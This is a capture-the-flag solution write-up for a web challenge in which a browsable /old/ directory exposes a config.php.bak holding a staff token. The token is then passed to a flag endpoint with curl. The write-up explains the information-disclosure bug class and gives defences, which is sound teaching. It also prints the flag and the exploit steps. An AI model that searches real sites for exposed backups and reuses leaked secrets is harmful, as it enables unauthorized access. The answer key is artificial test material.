# Status Desk — solution

```
rectf26{b4ckup_f1l3s_d0nt_g3t_d3l3t3d}
```

## 1. The page points at /old/

```
staff tooling lives under /old/ until the rewrite lands.
```

`GET /old/` is browsable, and lists `config.php.bak` and `notes.txt`. The backup
is served as source, because `.bak` is not a `.php` file as far as Apache is
concerned — so instead of executing, it hands you the file.

## 2. The backup contains the token

```php
return [
    'staff_token' => 'pd-m4int-7f3a91',
    'flag_path'   => '/var/www/flag.txt',
];
```

## 3. Use it

```bash
curl "http://host:8103/staff/flag.php?token=pd-m4int-7f3a91"
rectf26{b4ckup_f1l3s_d0nt_g3t_d3l3t3d}
```

## 4. The class of bug

This is **information disclosure** (CWE-538, insertion of sensitive information
into an externally accessible file; CWE-530, exposure of backup file). Nothing
was "hacked": the secret was published to the internet and then read.

The realistic variants are everywhere:

* editors that leave `index.php~`, `index.php.swp`, `.index.php.swp`;
* deploy scripts that `rsync` the working directory including `.git/`, `.env`,
  `*.bak`, `*.orig`;
* directory listings left on in a subtree nobody revisited after a migration.

Defences are boring and effective: build artifacts from a clean tree, deny
dotfiles and `*~`/`*.bak`/`*.swp` at the web server, and turn off `Options
Indexes` except where a listing is genuinely intended.

## 5. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py --url http://127.0.0.1:8103
```

## References

* OWASP WSTG, *Testing for Backup and Unreferenced Files*:
  <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information>
* OWASP, *Insecure Direct Object Reference / information disclosure*:
  <https://owasp.org/www-community/vulnerabilities/Information_exposure_through_query_strings_in_url>
* Apache `mod_autoindex` `Options Indexes` documentation:
  <https://httpd.apache.org/docs/2.4/mod/mod_autoindex.html>
* CWE-538 and CWE-530:
  <https://cwe.mitre.org/data/definitions/538.html>
